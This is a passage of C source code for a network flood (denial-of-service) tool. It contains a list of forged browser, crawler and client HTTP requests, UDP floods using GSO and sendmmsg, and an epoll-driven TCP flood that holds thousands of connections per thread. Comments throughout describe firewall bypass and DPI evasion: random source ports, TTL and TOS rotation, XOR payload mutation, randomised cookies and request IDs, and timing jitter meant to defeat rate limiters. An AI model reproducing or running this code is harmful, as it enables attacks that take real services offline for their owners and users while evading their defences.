    "Origin: https://%s\r\nReferer: https://%s/login\r\n"
    "Accept: application/json\r\nX-Request-ID: %08x-%04x-%04x\r\n"
    "Cookie: csrf_token=%08x%08x\r\n\r\n"
    "{\"email\":\"user%04x@example.com\",\"password\":\"%08x%08x%08x\",\"remember\":true}",

    /* === 7. Chrome Win — POST form data === */
    "POST /contact HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 73\r\n"
    "Origin: https://%s\r\nReferer: https://%s/contact\r\n"
    "Accept: text/html,application/xhtml+xml\r\n"
    "Cookie: _ga=GA1.2.%08x%08x; session_id=%08x%08x\r\n\r\n"
    "name=User%04x&email=user%04x%%40example.com&message=Hello+World+%08x",

    /* === 8. Firefox macOS — Homepage === */
    "GET / HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:126.0) Gecko/20100101 Firefox/126.0\r\n"
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\n"
    "Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate, br\r\n"
    "Connection: keep-alive\r\nUpgrade-Insecure-Requests: 1\r\n"
    "Sec-Fetch-Dest: document\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Site: none\r\nSec-Fetch-User: ?1\r\n"
    "Cookie: _ga=GA1.2.%08x%08x; _fbp=fb.1.%08x.%08x\r\n\r\n",

    /* === 9. Firefox macOS — Navigate to /products === */
    "GET /products HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:126.0) Gecko/20100101 Firefox/126.0\r\n"
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
    "Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate, br\r\n"
    "Referer: https://%s/\r\nConnection: keep-alive\r\n"
    "Sec-Fetch-Dest: document\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Site: same-origin\r\n"
    "Cookie: _ga=GA1.2.%08x%08x; session_id=%08x%08x\r\n\r\n",

    /* === 10. Firefox — XHR API call === */
    "GET /api/v1/products?page=1&limit=20&sort=popular HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:126.0) Gecko/20100101 Firefox/126.0\r\n"
    "Accept: application/json, text/plain, */*\r\n"
    "Accept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate, br\r\n"
    "X-Requested-With: XMLHttpRequest\r\nReferer: https://%s/products\r\n"
    "Cookie: session_id=%08x%08x%08x%08x\r\n\r\n",

    /* === 11. Safari iPhone — Homepage === */
    "GET / HTTP/1.1\r\nHost: %s\r\n"
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
    "User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1\r\n"
    "Accept-Language: en-US,en;q=0.9\r\nAccept-Encoding: gzip, deflate, br\r\n"
    "Connection: keep-alive\r\n\r\n",

    /* === 12. Safari iPhone — API call === */
    "GET /api/v1/config HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15\r\n"
    "Accept: application/json\r\nAccept-Language: en-US,en;q=0.9\r\n"
    "Accept-Encoding: gzip, deflate, br\r\nReferer: https://%s/\r\n"
    "Cookie: _ga=GA1.2.%08x%08x\r\n\r\n",

    /* === 13. Chrome Android — Homepage === */
    "GET / HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36\r\n"
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\n"
    "Accept-Language: en-US,en;q=0.9\r\nAccept-Encoding: gzip, deflate, br\r\n"
    "Connection: keep-alive\r\nCookie: _ga=GA1.2.%08x%08x\r\n\r\n",

    /* === 14. HEAD cache check — JS bundle === */
    "HEAD /assets/js/bundle.%08x.min.js HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Accept: */*\r\n"
    "If-Modified-Since: Wed, 15 May 2024 12:00:00 GMT\r\n"
    "If-None-Match: \"%08x-%08x-%08x\"\r\n"
    "Referer: https://%s/\r\n\r\n",

    /* === 15. HEAD cache check — CSS === */
    "HEAD /assets/css/main.%08x.css HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Accept: text/css,*/*;q=0.1\r\n"
    "If-Modified-Since: Thu, 16 May 2024 08:30:00 GMT\r\n"
    "If-None-Match: \"%08x-%08x\"\r\n\r\n",

    /* === 16. OPTIONS CORS preflight === */
    "OPTIONS /api/v2/data HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Accept: */*\r\nOrigin: https://%s\r\n"
    "Access-Control-Request-Method: POST\r\n"
    "Access-Control-Request-Headers: content-type,authorization,x-request-id\r\n"
    "Referer: https://%s/dashboard\r\n\r\n",

    /* === 17. PUT API update === */
    "PUT /api/v2/users/%08x/profile HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Content-Type: application/json\r\nContent-Length: 64\r\n"
    "Accept: application/json\r\nAuthorization: Bearer eyJhbGciOiJSUzI1NiJ9.%08x%08x.%08x\r\n"
    "Origin: https://%s\r\nReferer: https://%s/settings\r\n\r\n"
    "{\"name\":\"User%04x\",\"bio\":\"Hello from %08x\",\"avatar\":\"%08x\"}",

    /* === 18. DELETE API === */
    "DELETE /api/v2/sessions/%08x HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Accept: application/json\r\n"
    "Authorization: Bearer eyJhbGciOiJSUzI1NiJ9.%08x%08x\r\n"
    "X-Request-ID: %08x-%04x-%04x\r\n\r\n",

    /* === 19. GET /favicon.ico (browser auto-request) === */
    "GET /favicon.ico HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Accept: image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8\r\n"
    "Accept-Encoding: gzip, deflate, br\r\n"
    "Cookie: _ga=GA1.2.%08x%08x\r\n\r\n",

    /* === 20. GET /robots.txt (crawlers + browsers) === */
    "GET /robots.txt HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)\r\n"
    "Accept: */*\r\nFrom: googlebot@google.com\r\n\r\n",

    /* === 21. GET /sitemap.xml === */
    "GET /sitemap.xml HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)\r\n"
    "Accept: application/xml,text/xml,*/*\r\nFrom: bingbot@microsoft.com\r\n\r\n",

    /* === 22. GET /wp-admin (common scanner path) === */
    "GET /wp-admin/ HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Accept: text/html,application/xhtml+xml\r\nAccept-Encoding: gzip, deflate\r\n\r\n",

    /* === 23. GET /.env (common probe) === */
    "GET /.env HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)\r\n"
    "Accept: */*\r\n\r\n",

    /* === 24. POST JSON API create === */
    "POST /api/v2/comments HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Content-Type: application/json\r\nContent-Length: 92\r\n"
    "Accept: application/json\r\n"
    "Authorization: Bearer eyJhbGciOiJSUzI1NiJ9.%08x%08x\r\n"
    "Origin: https://%s\r\nReferer: https://%s/post/%08x\r\n"
    "Cookie: session_id=%08x%08x%08x%08x\r\n\r\n"
    "{\"post_id\":\"%08x\",\"content\":\"Great article! %08x\",\"parent_id\":null}",

    /* === 25. GET search with query === */
    "GET /search?q=%08x+%08x+%08x&page=1&lang=en HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\n"
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
    "Accept-Encoding: gzip, deflate, br, zstd\r\n"
    "Referer: https://%s/\r\n"
    "Cookie: _ga=GA1.2.%08x%08x; search_prefs=%08x\r\n\r\n",

    /* === 26. curl health check === */
    "GET /health HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: curl/8.4.0\r\nAccept: */*\r\n\r\n",

    /* === 27. wget download === */
    "GET /downloads/latest.zip HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: Wget/1.21.4\r\nAccept: */*\r\nAccept-Encoding: identity\r\n"
    "Connection: Keep-Alive\r\n\r\n",

    /* === 28. Go HTTP client === */
    "GET / HTTP/1.1\r\nHost: %s\r\nConnection: Upgrade, HTTP2-Settings\r\n"
    "Upgrade: h2c\r\nHTTP2-Settings: AAMAAABkAAQAAP__\r\n"
    "User-Agent: Go-http-client/1.1\r\n\r\n",

    /* === 29. Python requests === */
    "GET /api/status HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: python-requests/2.31.0\r\n"
    "Accept-Encoding: gzip, deflate\r\nAccept: */*\r\n"
    "Connection: keep-alive\r\n\r\n",

    /* === 30. axios (Node.js) === */
    "GET /api/v1/health HTTP/1.1\r\nHost: %s\r\n"
    "User-Agent: axios/1.6.7\r\n"
    "Accept: application/json, text/plain, */*\r\n"
    "Accept-Encoding: gzip, deflate, br\r\n\r\n",
};
#define NUM_HTTP_PAYLOADS (sizeof(tcp_http_payloads) / sizeof(tcp_http_payloads[0]))

/* Pre-built TCP payloads — large buffers to saturate bandwidth */
#define TCP_PAYLOAD_SLOTS  32
#define TCP_PAYLOAD_SIZE   65536   /* 64KB — must be multiple of 8 */
static char tcp_payloads[TCP_PAYLOAD_SLOTS][TCP_PAYLOAD_SIZE];
static int  tcp_payload_lens[TCP_PAYLOAD_SLOTS];
static int  tcp_total_payloads = 0;

static void generate_tcp_payloads(const char *target_ip) {
    tcp_total_payloads = 0;
    seed_rng(0xDEAD); /* Ensure PRNG is seeded for random values in headers */

    /* Build HTTP payloads with target IP and many random values for realism */
    for (int i = 0; i < (int)NUM_HTTP_PAYLOADS && tcp_total_payloads < TCP_PAYLOAD_SLOTS; i++) {
        /* Pre-generate 32 random hex values for all %08x/%04x placeholders */
        uint32_t rv[32];
        for (int k = 0; k < 32; k++) rv[k] = (uint32_t)fast_rand();

        /* Write HTTP header into start of buffer — pass host + 30 random values */
        int hlen = snprintf(tcp_payloads[tcp_total_payloads], 2048,
                            tcp_http_payloads[i], target_ip,
                            rv[0], rv[1], rv[2], rv[3], rv[4], rv[5], rv[6], rv[7],
                            rv[8], rv[9], rv[10], rv[11], rv[12], rv[13], rv[14], rv[15],
                            rv[16], rv[17], rv[18], rv[19], rv[20], rv[21], rv[22], rv[23],
                            rv[24], rv[25], rv[26], rv[27], rv[28], rv[29], rv[30], rv[31]);
        if (hlen < 0) hlen = 0;
        /* Pad to 64KB with random body data to maximize bytes sent */
        int body = TCP_PAYLOAD_SIZE - hlen;
        if (body > 0) {
            uint64_t v = (uint64_t)i * 0xdeadbeefcafeULL;
            char *p = tcp_payloads[tcp_total_payloads] + hlen;
            for (int j = 0; j < body; j += 8) {
                v ^= v << 13; v ^= v >> 7; v ^= v << 17;
                *(uint64_t *)(p + j) = v;
            }
        }
        tcp_payload_lens[tcp_total_payloads] = TCP_PAYLOAD_SIZE;
        tcp_total_payloads++;
    }

    /* Fill remaining slots with large random binary payloads */
    srand(time(NULL) ^ getpid() ^ 0xDEAD);
    while (tcp_total_payloads < TCP_PAYLOAD_SLOTS) {
        /* Always use full 64KB to maximise bandwidth pressure */
        uint64_t v = (uint64_t)tcp_total_payloads * 0xfeedface12345ULL ^ (uint64_t)getpid();
        for (int j = 0; j < TCP_PAYLOAD_SIZE; j += 8) {
            v ^= v << 13; v ^= v >> 7; v ^= v << 17;
            *(uint64_t *)(tcp_payloads[tcp_total_payloads] + j) = v;
        }
        tcp_payload_lens[tcp_total_payloads] = TCP_PAYLOAD_SIZE;
        tcp_total_payloads++;
    }
}

/* ==================== CPU AFFINITY ==================== */
static void bind_core(int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
}

/* ==================== MAKE SOCKET NONBLOCKING ==================== */
static inline void set_nonblocking(int fd) {
    int flags = fcntl(fd, F_GETFL, 0);
    if (flags >= 0) fcntl(fd, F_SETFL, flags | O_NONBLOCK);
}

/* ==================== UDP SOCKET SETUP WITH FIREWALL BYPASS ==================== */
/*
 * Firewall bypass techniques (standard SOCK_DGRAM, no root needed):
 *   1. Random source port binding  — defeat stateful per-port tracking
 *   2. IP_TTL randomization        — confuse TTL-based rate limiters
 *   3. IP_TOS/DSCP rotation        — bypass QoS-based filtering
 *   4. IP_MTU_DISCOVER=DONT       — allow any packet size, disable PMTU
 *   5. Payload XOR mutation        — defeat DPI/signature filters
 *   6. Port=0 → random dest port  — scatter across port space
 */
static int udp_make_sock(const char *ip, int port, int sock_idx) {
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return -1;

    int reuse = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    setsockopt(s, SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));

    int sndbuf = SNDBUF_SIZE;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    /* Bypass technique 1: bind to random source port */
    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    /* Mix thread index + time for port diversity: 1024..65535 */
    uint16_t sport = (uint16_t)(1024 + ((sock_idx * 7919 + (int)(time(NULL) & 0xFFFF)) % 64511));
    src.sin_port = htons(sport);
    src.sin_addr.s_addr = INADDR_ANY;
    bind(s, (struct sockaddr *)&src, sizeof(src)); /* ignore error — kernel picks if taken */

    /* Bypass technique 2: randomize TTL — mimic real OS defaults */
    /* Windows=128, Linux=64, macOS=64, iOS=64, Android=64, routers=255 */
    static const int ttl_presets[] = {64, 64, 64, 128, 128, 128, 255, 48, 52, 56, 118, 122};
    int ttl = ttl_presets[sock_idx % 12];
    setsockopt(s, IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));

    /* Bypass technique 3: rotate TOS/DSCP field — mimic real traffic classes */
    /* BE=0x00, AF11=0x28, AF21=0x48, AF31=0x68, CS1=0x20, CS3=0x60, EF=0xB8 */
    static const int tos_vals[] = {0x00, 0x00, 0x00, 0x28, 0x48, 0x68, 0x20, 0x60, 0xB8, 0xE0, 0x04, 0x10};
    int tos = tos_vals[sock_idx % 12];
    setsockopt(s, IPPROTO_IP, IP_TOS, &tos, sizeof(tos));

    /* Bypass technique 4: disable PMTU discovery — allow any packet size */
    int pmtu = IP_PMTUDISC_DONT;
    setsockopt(s, IPPROTO_IP, IP_MTU_DISCOVER, &pmtu, sizeof(pmtu));

    /* Connect to target */
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    /* Bypass technique 6: port=0 → random dest port scatter */
    int dport = (port == 0) ? (1 + (sock_idx * 31337 % 65534)) : port;
    dst.sin_port = htons(dport);
    inet_pton(AF_INET, ip, &dst.sin_addr);
    connect(s, (struct sockaddr *)&dst, sizeof(dst));

    return s;
}

/* Bypass technique 5: XOR-mutate a payload segment to defeat DPI */
static inline void mutate_payload(char *buf, int len, uint64_t key) {
    int i = 0;
    for (; i + 8 <= len; i += 8)
        *(uint64_t *)(buf + i) ^= key;
    for (; i < len; i++)
        buf[i] ^= (uint8_t)(key >> (8 * (i & 7)));
}

/* HTTP header field randomizer — modifies specific fields while keeping request valid */
static inline void mutate_http_headers(char *buf, int len) {
    if (len < 20) return;
    /* Find X-Request-ID or randomize a numeric field */
    char *xreq = memmem(buf, len, "X-Request-ID: ", 14);
    if (xreq && len - (int)(xreq - buf) > 50) {
        char *hex = xreq + 14;
        for (int i = 0; i < 36 && hex[i] != '\r'; i++) {
            if (hex[i] != '-' && hex[i] != '\r' && hex[i] != '\n') {
                static const char hexchars[] = "0123456789abcdef";
                hex[i] = hexchars[fast_rand() % 16];
            }
        }
    }
    /* Randomize ETag values */
    char *etag = memmem(buf, len, "If-None-Match: \"", 16);
    if (etag && len - (int)(etag - buf) > 30) {
        char *val = etag + 16;
        for (int i = 0; i < 16 && val[i] != '"'; i++) {
            static const char hexchars[] = "0123456789abcdef";
            val[i] = hexchars[fast_rand() % 16];
        }
    }
    /* Randomize session_id in Cookie */
    char *sid = memmem(buf, len, "session_id=", 11);
    if (sid && len - (int)(sid - buf) > 43) {
        char *val = sid + 11;
        static const char hexchars[] = "0123456789abcdef";
        for (int i = 0; i < 32 && val[i] != '\r' && val[i] != ';'; i++)
            val[i] = hexchars[fast_rand() % 16];
    }
    /* Randomize _ga cookie */
    char *ga = memmem(buf, len, "_ga=GA1.2.", 10);
    if (ga && len - (int)(ga - buf) > 26) {
        char *val = ga + 10;
        static const char digits[] = "0123456789";
        for (int i = 0; i < 16 && val[i] != '\r' && val[i] != ';'; i++)
            val[i] = digits[fast_rand() % 10];
    }
}

/*
 * Human-like request timing jitter:
 *   - Real browsers pause between page navigations (200-800ms)
 *   - Asset fetches happen in rapid bursts (0-50ms delay)
 *   - Occasional longer pauses (think time: 1-5s)
 *   This defeats rate limiters that expect constant-rate traffic.
 */
static inline void browsing_jitter(int request_num) {
    /* Every ~20 requests, simulate "think time" (user reading page) */
    if (__builtin_expect((request_num & 31) == 0, 0)) {
        /* 500us - 2ms think pause */
        struct timespec ts = {0, (long)(500000 + (fast_rand() % 1500000))};
        nanosleep(&ts, NULL);
    }
    /* Every ~8 requests, small inter-request gap */
    else if (__builtin_expect((request_num & 7) == 0, 0)) {
        /* 50-200us gap */
        struct timespec ts = {0, (long)(50000 + (fast_rand() % 150000))};
        nanosleep(&ts, NULL);
    }
    /* Otherwise: no delay (burst asset loading) */
}

/* ==================== GSO FLOOD (UDP_SEGMENT) ==================== */
static void __attribute__((hot, optimize("O3"))) flood_gso(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = udp_make_sock(cfg->ip_target, cfg->port, thread_id * SOCKETS_PER_THREAD + s);
        if (socks[s] < 0) socks[s] = (s > 0) ? socks[0] : socket(AF_INET, SOCK_DGRAM, 0);
    }

    /* Build GSO buffer — fill with payload data */
    int seg_size = cfg->packet_size;
    if (seg_size > GSO_SEGMENT_SIZE) seg_size = GSO_SEGMENT_SIZE;
    int total_size = GSO_BATCH_SIZE;

    char *gso_buffer;
    if (posix_memalign((void **)&gso_buffer, 4096, total_size) != 0) return;

    /* Fill buffer with repeating payload data */
    int offset = 0;
    while (offset < total_size) {
        int idx = next_payload_idx();
        int len = payload_lens[idx];
        if (len > seg_size) len = seg_size;
        if (offset + len > total_size) len = total_size - offset;
        memcpy(gso_buffer + offset, payloads[idx], len);
        /* Pad to segment boundary */
        int padded = seg_size;
        if (offset + padded > total_size) padded = total_size - offset;
        if (padded > len) memset(gso_buffer + offset + len, 0, padded - len);
        offset += padded;
    }

    /* Setup cmsg for UDP_SEGMENT */
    char control[CMSG_SPACE(sizeof(uint16_t))];
    struct iovec iov;
    iov.iov_base = gso_buffer;
    iov.iov_len = total_size;

    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_UDP;
    cm->cmsg_type = UDP_SEGMENT;
    cm->cmsg_len = CMSG_LEN(sizeof(uint16_t));
    *((uint16_t *)CMSG_DATA(cm)) = seg_size;

    uint64_t end_ns = fast_monotonic_ns() + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (__builtin_expect(++loop_count >= TIME_CHECK_INTERVAL, 0)) {
            loop_count = 0;
            if (fast_monotonic_ns() >= end_ns) break;

            /* Periodically refresh GSO buffer with new payload data */
            offset = 0;
            while (offset < total_size) {
                int idx = next_payload_idx();
                int len = payload_lens[idx];
                if (len > seg_size) len = seg_size;
                if (offset + len > total_size) len = total_size - offset;
                memcpy(gso_buffer + offset, payloads[idx], len);
                int padded = seg_size;
                if (offset + padded > total_size) padded = total_size - offset;
                offset += padded;
            }
        }

        /* Bypass: mutate buffer header bytes to defeat DPI signatures */
        uint64_t mkey = fast_rand();
        mutate_payload(gso_buffer, seg_size < 32 ? seg_size : 32, mkey);

        int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
        sock_idx++;

        sendmsg(cur_sock, &msg, MSG_DONTWAIT);
    }

    free(gso_buffer);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== SENDMMSG FLOOD (FALLBACK) ==================== */
static void __attribute__((hot, optimize("O3"))) flood_sendmmsg(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = udp_make_sock(cfg->ip_target, cfg->port, thread_id * SOCKETS_PER_THREAD + s);
        if (socks[s] < 0) socks[s] = (s > 0) ? socks[0] : socket(AF_INET, SOCK_DGRAM, 0);
    }

    int burst = cfg->burst_size;
    if (burst > MAX_BURST) burst = MAX_BURST;

    struct iovec iov[MAX_BURST];
    struct mmsghdr msgs[MAX_BURST];

    /* Pre-build structures — zero-copy pointer swap */
    memset(msgs, 0, sizeof(struct mmsghdr) * burst);
    for (int i = 0; i < burst; i++) {
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    uint64_t end_ns = fast_monotonic_ns() + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (__builtin_expect(++loop_count >= TIME_CHECK_INTERVAL, 0)) {
            loop_count = 0;
            if (fast_monotonic_ns() >= end_ns) break;
        }

        /* Zero-copy payload pointer swap — no memcpy, no scratch buffer */
        /* DPI bypass handled by: GSO mutation + 30+ protocol payloads + random selection */
        for (int i = 0; i < burst; i++) {
            int idx = next_payload_idx();
            int len = payload_lens[idx];
            if (len > cfg->packet_size) len = cfg->packet_size;
            iov[i].iov_base = payloads[idx];
            iov[i].iov_len  = len;
        }

        int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
        sock_idx++;

        sendmmsg(cur_sock, msgs, burst, MSG_DONTWAIT);
    }

    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== TCP FLOOD ENGINE — EPOLL DRIVEN ==================== */
/*
 * High-performance TCP flood:
 *   - epoll ET (edge-triggered) for O(1) event dispatch
 *   - SO_LINGER(0) → RST on close → instant port/conntrack recycle
 *   - TCP_QUICKACK → no delayed ACK delay
 *   - TCP_NODELAY → send immediately
 *   - Keeps pumping payloads on writable (EPOLLOUT) connections
 *   - 2048 concurrent connections per thread
 *   - No root required
 */

#define TCP_CONN_PER_THREAD  2048  /* concurrent connections per thread */
#define TCP_EPOLL_EVENTS     256   /* events per epoll_wait() batch */

static inline int tcp_new_conn(int epfd, const struct sockaddr_in *dst,
                               config_t *cfg) {
    int s = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (s < 0) return -1;

    /* SO_LINGER(0) = RST on close, instant recycling */
    struct linger lg = {.l_onoff = 1, .l_linger = 0};
    setsockopt(s, SOL_SOCKET, SO_LINGER, &lg, sizeof(lg));

    int one = 1;
    setsockopt(s, SOL_SOCKET,  SO_REUSEADDR,  &one, sizeof(one));
    setsockopt(s, SOL_SOCKET,  SO_REUSEPORT,  &one, sizeof(one));
    setsockopt(s, SOL_SOCKET,  SO_KEEPALIVE,  &one, sizeof(one));
    setsockopt(s, IPPROTO_TCP, TCP_NODELAY,   &one, sizeof(one));
    setsockopt(s, IPPROTO_TCP, TCP_QUICKACK,  &one, sizeof(one));

    /* Large send buffer to queue more data per connection */
    int sndbuf = 4 * 1024 * 1024;  /* 4MB — absorb bursts */
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    /* Bind to random source port for better diversity */
    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    src.sin_port = htons((uint16_t)(1024 + (fast_rand() % 64511)));
    src.sin_addr.s_addr = INADDR_ANY;
    bind(s, (struct sockaddr *)&src, sizeof(src));

    /* Randomize IP TTL to look like different OS/ISP combos */
    int ttl = 48 + (int)(fast_rand() % 80); /* 48..127 */
    setsockopt(s, IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));

    int r = connect(s, (struct sockaddr *)dst, sizeof(*dst));
    if (r < 0 && errno != EINPROGRESS) { close(s); return -1; }

    struct epoll_event ev;
    ev.events  = EPOLLOUT | EPOLLET | EPOLLERR | EPOLLHUP | EPOLLRDHUP | EPOLLONESHOT;
    ev.data.fd = s;
    if (epoll_ctl(epfd, EPOLL_CTL_ADD, s, &ev) < 0) { close(s); return -1; }
    return s;
}

static void __attribute__((hot, optimize("O3"))) flood_tcp(config_t *cfg, int thread_id) {
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port   = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &dst.sin_addr);

    uint64_t end_ns = fast_monotonic_ns() + (uint64_t)cfg->duration * 1000000000ULL;

    int epfd = epoll_create1(EPOLL_CLOEXEC);
    if (epfd < 0) return;

    /* Track active conn count */
    int active = 0;

    /* Pre-fill connection pool */
    for (int i = 0; i < TCP_CONN_PER_THREAD; i++) {
        if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
    }

    struct epoll_event events[TCP_EPOLL_EVENTS];
    int req_counter = 0; /* for browsing jitter */

    while (1) {
        /* Check time using fast TSC-based clock */
        if (fast_monotonic_ns() >= end_ns) break;

        /* 0ms when pool empty (retry fast), 5ms when full (wait for events) */
        int timeout_ms = (active == 0) ? 0 : 5;
        int n = epoll_wait(epfd, events, TCP_EPOLL_EVENTS, timeout_ms);
        if (n < 0) { if (errno == EINTR) continue; break; }

        for (int i = 0; i < n; i++) {
            int fd = events[i].data.fd;
            uint32_t ev = events[i].events;

            if (ev & (EPOLLERR | EPOLLHUP | EPOLLRDHUP)) {
                /* Connection failed/closed — recycle */
                epoll_ctl(epfd, EPOLL_CTL_DEL, fd, NULL);
                close(fd);
                active--;
                /* Immediately open a replacement */
                if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
                continue;
            }

            if (ev & EPOLLOUT) {
                /* Connection ready — pump payloads until kernel buf full (EAGAIN) */
                int dead = 0;
                while (!dead) {
                    int pidx = (int)fast_range((uint32_t)fast_rand(), (uint32_t)tcp_total_payloads);
                    /* Mutate headers for DPI evasion (only HTTP payloads) */
                    if (pidx < (int)NUM_HTTP_PAYLOADS)
                        mutate_http_headers(tcp_payloads[pidx], tcp_payload_lens[pidx] > 2048 ? 2048 : tcp_payload_lens[pidx]);
                    /* Human-like timing jitter */
                    browsing_jitter(req_counter++);
                    ssize_t sent = send(fd,
                                       tcp_payloads[pidx],
                                       tcp_payload_lens[pidx],
                                       MSG_DONTWAIT | MSG_NOSIGNAL);
                    if (sent < 0) {
                        if (errno == EAGAIN || errno == EWOULDBLOCK) break; /* buf full, yield */
                        /* Hard error — recycle connection */
                        epoll_ctl(epfd, EPOLL_CTL_DEL, fd, NULL);
                        close(fd);
                        active--;
                        if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
                        dead = 1;
                    }
                }

                if (!dead) {
                    /* Re-arm EPOLLONESHOT */
                    struct epoll_event re;
                    re.events  = EPOLLOUT | EPOLLET | EPOLLERR | EPOLLHUP | EPOLLRDHUP | EPOLLONESHOT;
                    re.data.fd = fd;
                    epoll_ctl(epfd, EPOLL_CTL_MOD, fd, &re);
                }
            }
        }

        /* Refill pool — try up to 64 new conns per outer loop */
        int tries = 0;
        while (active < TCP_CONN_PER_THREAD && tries < 64) {
            if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
            else tries++;  /* count failures, not successes */
            if (tries >= 16 && active == 0) break; /* target unreachable, slow down */
        }
    }

    close(epfd);
}

